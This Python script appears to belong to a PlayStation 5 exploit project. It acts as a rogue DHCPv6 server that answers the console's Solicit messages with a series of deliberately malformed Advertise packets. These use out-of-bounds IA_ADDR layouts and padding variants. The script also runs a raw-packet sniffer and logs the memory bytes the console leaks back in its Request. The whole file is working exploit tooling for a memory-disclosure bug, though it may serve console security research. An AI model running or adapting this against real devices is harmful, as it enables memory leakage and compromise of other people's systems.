#!/usr/bin/env python3
"""Diagnostic for the OOB-Advertise rejection problem.

On each DHCPv6 Solicit from the PS5 it sends a different Advertise variant
(well-formed baselines + several OOB layouts) so we can find what the PS5
accepts. In parallel an AF_PACKET sniffer logs L2/IPv6/ICMPv6/DHCPv6 traffic
between us and the PS5 (NDP resolution, fragments, ICMPv6 errors, ...).

Usage:
    python3 tools/diag_oob.py --iface eth0 --target-ip 192.168.1.199 \
        --target-ll fe80::ca4a:a0ff:fe56:44e7 --duration 300
"""
import argparse
import os
import select
import socket
import struct
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import poc
from poc import (dhcp6_option, dhcp6_msg, server_duid, resolve_interface,
                 DHCP6_ADVERTISE, DHCP6_SOLICIT, DHCP6_REQUEST, DHCP6_REPLY,
                 OPT_CLIENTID, OPT_SERVERID, OPT_IA_NA, OPT_IA_ADDR,
                 OPT_STATUS, OPT_DNS_SERVERS, parse_dhcp6, extract_iaid,
                 extract_ia_addr)

MSG_NAMES = {1: 'Solicit', 2: 'Advertise', 3: 'Request', 4: 'Confirm',
             5: 'Renew', 6: 'Rebind', 7: 'Reply', 8: 'Release', 9: 'Decline',
             11: 'Information-request'}
ICMP_NAMES = {1: 'DestUnreach', 2: 'PacketTooBig', 3: 'TimeExceeded',
              4: 'ParamProblem', 128: 'EchoReq', 129: 'EchoRep',
              133: 'RS', 134: 'RA', 135: 'NS', 136: 'NA', 137: 'Redirect'}


def ip6(b):
    return socket.inet_ntop(socket.AF_INET6, b)


# ─── Variant builders ───────────────────────────────────────────────

def _dns_opt():
    return dhcp6_option(OPT_DNS_SERVERS,
                        socket.inet_pton(socket.AF_INET6, '2001:0d20::1'))


def _status_opt():
    return dhcp6_option(OPT_STATUS, struct.pack('>H', 0))


def _wf_iana(iaid, addr16, t1=1800, t2=2880, pref=3600, valid=7200):
    d = iaid + struct.pack('>II', t1, t2)
    d += dhcp6_option(OPT_IA_ADDR, addr16 + struct.pack('>II', pref, valid))
    return dhcp6_option(OPT_IA_NA, d)


def _wf(txid, cid, iaid, addr16, with_dns=True):
    opts = dhcp6_option(OPT_CLIENTID, cid) + dhcp6_option(OPT_SERVERID, server_duid())
    opts += _wf_iana(iaid, addr16)
    opts += _status_opt()
    if with_dns:
        opts += _dns_opt()
    return dhcp6_msg(DHCP6_ADVERTISE, txid, opts)


def _wf_2044(txid, cid, iaid, addr16):
    """Well-formed small Advertise padded to 2044 via top-level 0x7FFC option."""
    opts = dhcp6_option(OPT_CLIENTID, cid) + dhcp6_option(OPT_SERVERID, server_duid())
    opts += _wf_iana(iaid, addr16) + _status_opt() + _dns_opt()
    cur = 4 + len(opts)
    pad_len = max(2044 - cur - 4, 0)
    opts += dhcp6_option(0x7FFC, b'\x00' * pad_len)
    return dhcp6_msg(DHCP6_ADVERTISE, txid, opts)


def _oob(txid, cid, iaid, addr8=b'\x20\x01\x0d\xb8\x9f\x9f\x41\xff',
         pre=b'', post=b'', full_iaddr=False, pad_type=0xFFFF, total=2044):
    """OOB Advertise. addr8 = first 8 bytes of the 16-byte IA_ADDR address."""
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())
    iaddr_payload_len = 24 if full_iaddr else 8
    non_pad = (4 + len(cid_opt) + len(sid_opt) + len(pre)
               + 4 + 4 + 8 + 4 + 4 + iaddr_payload_len + len(post))
    pad_data = max(total - non_pad, 0)
    pad = bytes(range(256)) * (pad_data // 256) + bytes(range(pad_data % 256))
    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', pad_type, pad_data) + pad
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24) + addr8
    if full_iaddr:
        ia_data += b'\x9f\x41\xff\x9f\x41\xff\x9f\x41'
        ia_data += struct.pack('>II', 300, 600)
    pkt = cid_opt + sid_opt + pre + dhcp6_option(OPT_IA_NA, ia_data) + post
    return dhcp6_msg(DHCP6_ADVERTISE, txid, pkt)


def _wf_innerpad(txid, cid, iaid, pad_len=None, total=None):
    """Well-formed Advertise with a 0xFFFF pad sub-option inside IA_NA."""
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())
    st, dn = _status_opt(), _dns_opt()

    def build(plen):
        pad = bytes(range(256)) * (plen // 256) + bytes(range(plen % 256))
        d = iaid + struct.pack('>II', 1800, 2880)
        d += struct.pack('>HH', 0xFFFF, plen) + pad
        d += dhcp6_option(OPT_IA_ADDR, RA_ADDR + struct.pack('>II', 3600, 7200))
        opts = cid_opt + sid_opt + dhcp6_option(OPT_IA_NA, d) + st + dn
        return dhcp6_msg(DHCP6_ADVERTISE, txid, opts)

    if total is not None:
        pad_len = total - len(build(0))
    return build(max(pad_len, 0))


def _oob_small(txid, cid, iaid, pad_len=60):
    """OOB Advertise (truncated IA_ADDR) but small total size (~200B)."""
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())
    pre = _status_opt() + _dns_opt()
    pad = bytes(range(256)) * (pad_len // 256) + bytes(range(pad_len % 256))
    ia = iaid + struct.pack('>II', 3600, 5400)
    ia += struct.pack('>HH', 0xFFFF, pad_len) + pad
    ia += struct.pack('>HH', OPT_IA_ADDR, 24) + b'\x20\x01\x0d\x20\x00\x00\x00\x00'
    return dhcp6_msg(DHCP6_ADVERTISE, txid,
                     cid_opt + sid_opt + pre + dhcp6_option(OPT_IA_NA, ia))


def _oob_multi_iaddr(txid, cid, iaid):
    """OOB Advertise padded with repeated *valid* IA_ADDR sub-options."""
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())
    pre = _status_opt() + _dns_opt()
    full = dhcp6_option(OPT_IA_ADDR, RA_ADDR + struct.pack('>II', 3600, 7200))
    tail = struct.pack('>HH', OPT_IA_ADDR, 24) + b'\x20\x01\x0d\x20\x00\x00\x00\x00'
    base = 4 + len(cid_opt) + len(sid_opt) + len(pre) + 4 + 12 + len(tail)
    rem = 2044 - base
    k, left = divmod(rem, len(full))
    if left and left < 4:
        k -= 1
        left += len(full)
    body = full * k
    if left:
        body += dhcp6_option(0x7FFC, b'\x00' * (left - 4))
    ia = iaid + struct.pack('>II', 3600, 5400) + body + tail
    pkt = dhcp6_msg(DHCP6_ADVERTISE, txid,
                    cid_opt + sid_opt + pre + dhcp6_option(OPT_IA_NA, ia))
    assert len(pkt) == 2044, len(pkt)
    return pkt


RA_ADDR = socket.inet_pton(socket.AF_INET6, '2001:0d20::34')
DB8_ADDR = socket.inet_pton(socket.AF_INET6, '2001:db8::34')
RA_PFX8 = b'\x20\x01\x0d\x20\x00\x00\x00\x00'

VARIANTS = [
    ('wf-size-1382',    lambda t, c, i: _wf_innerpad(t, c, i, total=1382)),
    ('oob-1382-ra',     lambda t, c, i: _oob(t, c, i, RA_PFX8,
                                             pre=_status_opt() + _dns_opt(), total=1382)),
    ('wf-size-1380',    lambda t, c, i: _wf_innerpad(t, c, i, total=1380)),
    ('oob-1380-ra',     lambda t, c, i: _oob(t, c, i, RA_PFX8,
                                             pre=_status_opt() + _dns_opt(), total=1380)),
    ('wf-size-1378',    lambda t, c, i: _wf_innerpad(t, c, i, total=1378)),
    ('oob-1378-ra',     lambda t, c, i: _oob(t, c, i, RA_PFX8,
                                             pre=_status_opt() + _dns_opt(), total=1378)),
    ('wf-size-1279',    lambda t, c, i: _wf_innerpad(t, c, i, total=1279)),
    ('wf-size-1376',    lambda t, c, i: _wf_innerpad(t, c, i, total=1376)),
]


def _reply(txid, cid, iaid):
    d = iaid + struct.pack('>II', 1800, 2880)
    d += dhcp6_option(OPT_IA_ADDR, RA_ADDR + struct.pack('>II', 3600, 7200))
    opts = dhcp6_option(OPT_CLIENTID, cid) + dhcp6_option(OPT_SERVERID, server_duid())
    opts += dhcp6_option(OPT_IA_NA, d) + _status_opt() + _dns_opt()
    return dhcp6_msg(7, txid, opts)


# ─── AF_PACKET sniffer ─────────────────────────────────────────────

def sniffer(iface, target_ll, stop):
    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW,
                          socket.htons(0x86DD))
        s.bind((iface, 0))
        s.settimeout(0.2)
    except Exception as e:
        print(f'[CAP] sniffer unavailable: {e}', flush=True)
        return

    def log(line):
        print(f'[CAP] {line}', flush=True)

    while not stop.is_set():
        try:
            frame, addr = s.recvfrom(65535)
        except socket.timeout:
            continue
        except OSError:
            break
        if len(frame) < 14 + 40:
            continue
        pkttype = addr[2] if len(addr) > 2 else 0
        direction = 'OUT' if pkttype == 4 else 'IN'
        nh = frame[14 + 6]
        src = ip6(frame[14 + 8:14 + 24])
        dst = ip6(frame[14 + 24:14 + 40])
        payload = frame[14 + 40:]
        first_frag = True
        frag_info = ''
        if nh == 44:  # IPv6 fragment
            if len(payload) < 8:
                continue
            nxt = payload[0]
            off_flags = struct.unpack('>H', payload[2:4])[0]
            ident = struct.unpack('>I', payload[4:8])[0]
            offset = (off_flags >> 3) * 8
            mflag = 'M' if (off_flags & 1) else ''
            if offset == 0:
                nh = nxt
                payload = payload[8:]
                frag_info = f'FRAG(id=0x{ident:x},off=0,M={mflag}) '
            else:
                if target_ll in (src, dst):
                    log(f'{direction} {src} -> {dst} FRAG off={offset} id=0x{ident:x} next={nxt}')
                continue
        if nh == 17:  # UDP
            if len(payload) < 8:
                continue
            sport, dport = struct.unpack('>HH', payload[:4])
            data = payload[8:]
            if (sport in (546, 547) or dport in (546, 547)) and (not target_ll or target_ll in (src, dst)):
                if data:
                    mt = data[0]
                    txid = data[1:4].hex()
                    summ = []
                    off = 4
                    while off + 4 <= len(data):
                        ot, ol = struct.unpack('>HH', data[off:off + 4])
                        summ.append(f'{ot}:{ol}')
                        off += 4 + ol
                    log(f'{direction} {frag_info}UDP {src}:{sport} -> {dst}:{dport} '
                        f'{MSG_NAMES.get(mt, mt)} txid={txid} len={len(data)} opts=[{" ".join(summ)}]')
        elif nh == 58:  # ICMPv6
            if len(payload) < 4:
                continue
            itype, code = payload[0], payload[1]
            interesting = ((target_ll in (src, dst)) if target_ll else True) \
                          or itype in (1, 2, 3, 4)
            if not interesting:
                continue
            extra = ''
            if itype in (135, 136) and len(payload) >= 24:
                tgt = ip6(payload[8:24])
                extra = f' target={tgt}'
            log(f'{direction} {src} -> {dst} ICMPv6 {ICMP_NAMES.get(itype, itype)}({code}){extra}')
    s.close()


# ─── Main ──────────────────────────────────────────────────────────

def dump_opts(opts):
    parts = []
    for ot, od in opts.items():
        hx = od.hex()
        if len(hx) > 64:
            hx = hx[:64] + '...'
        parts.append(f'type={ot} len={len(od)} data={hx}')
    return ' | '.join(parts)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--iface', default='eth0')
    ap.add_argument('--target-ip', default='192.168.1.199')
    ap.add_argument('--target-ll', default=None,
                    help='PS5 link-local (e.g. fe80::ca4a:a0ff:fe56:44e7)')
    ap.add_argument('--duration', type=int, default=300)
    ap.add_argument('--no-sniff', action='store_true')
    ap.add_argument('--variants', default=None,
                    help='comma-separated subset of variant names (default: all, OOB first)')
    args = ap.parse_args()

    variants = VARIANTS
    if args.variants:
        by_name = dict(VARIANTS)
        variants = [(n.strip(), by_name[n.strip()]) for n in args.variants.split(',')]

    resolve_interface(args.iface)
    target_ll = args.target_ll.lower() if args.target_ll else None

    stop = threading.Event()
    if not args.no_sniff:
        th = threading.Thread(target=sniffer,
                              args=(args.iface, target_ll, stop),
                              daemon=True)
        th.start()

    sock, ifidx = poc.create_socket()
    try:
        mtu = open(f'/sys/class/net/{args.iface}/mtu').read().strip()
    except OSError:
        mtu = '?'
    print(f'[*] iface={args.iface} ifidx={ifidx} mtu={mtu} target_ll={target_ll}', flush=True)
    print('[*] Sending RA; trigger "Test Internet Connection" on the PS5 now.', flush=True)
    print(f'[*] {len(variants)} variants will be cycled on each PS5 Solicit: {[n for n,_ in variants]}', flush=True)
    poc.send_ra()

    t0 = time.time()
    last_ra = time.time()
    vidx = 0
    last_variant = None
    seen_txids = set()
    replied = set()

    while time.time() - t0 < args.duration:
        if time.time() - last_ra >= 10:
            poc.send_ra()
            last_ra = time.time()
        rem = min(1.0, max(0.001, args.duration - (time.time() - t0)))
        ready, _, _ = select.select([sock], [], [], rem)
        if not ready:
            continue
        try:
            data, _, _, addr = sock.recvmsg(4096, 1024)
        except OSError:
            continue
        src = (addr[0] or '').split('%')[0].lower()
        mt, txid, opts = parse_dhcp6(data)
        name = MSG_NAMES.get(mt, str(mt))
        if target_ll and src != target_ll:
            print(f'    (ignoring {name} from {src} — not target)', flush=True)
            continue
        if mt == DHCP6_SOLICIT:
            if txid not in seen_txids:
                seen_txids.add(txid)
                cid = opts.get(OPT_CLIENTID, b'')
                print(f'\n[SOLICIT] txid={txid.hex()} from {src}', flush=True)
                print(f'  cid={cid.hex()}', flush=True)
                print(f'  opts: {dump_opts(opts)}', flush=True)
                ia_na = opts.get(OPT_IA_NA, b'')
                print(f'  IA_NA: {ia_na.hex()}', flush=True)
            cid = opts.get(OPT_CLIENTID, b'')
            iaid = extract_iaid(opts.get(OPT_IA_NA, b''))
            vname, vfn = variants[vidx % len(variants)]
            vidx += 1
            pkt = vfn(txid, cid, iaid)
            poc.send_pkt(sock, pkt, src, ifidx)
            last_variant = vname
            print(f'[TRY] sent variant "{vname}" ({len(pkt)}B) to {src}', flush=True)
        elif mt == DHCP6_REQUEST:
            addr16, pref, valid = extract_ia_addr(opts)
            print(f'\n[REQUEST] *** PS5 ACCEPTED variant "{last_variant}" ***', flush=True)
            print(f'  txid={txid.hex()} from {src}', flush=True)
            print(f'  opts: {dump_opts(opts)}', flush=True)
            if addr16:
                print(f'  IA_ADDR={addr16.hex()} pref=0x{pref:08x} valid=0x{valid:08x}', flush=True)
                print(f'  leaked={addr16[12:16].hex()}{struct.pack(">I", pref).hex()}'
                      f'{struct.pack(">I", valid).hex()}', flush=True)
            if txid not in replied:
                replied.add(txid)
                cid = opts.get(OPT_CLIENTID, b'')
                iaid = extract_iaid(opts.get(OPT_IA_NA, b''))
                poc.send_pkt(sock, _reply(txid, cid, iaid), src, ifidx)
                print(f'  [REPLY] sent short Reply to complete the exchange', flush=True)
        else:
            print(f'    (saw {name} from {src} txid={txid.hex() if txid else ""})', flush=True)

    stop.set()
    sock.close()
    print('[*] diag done', flush=True)


if __name__ == '__main__':
    main()
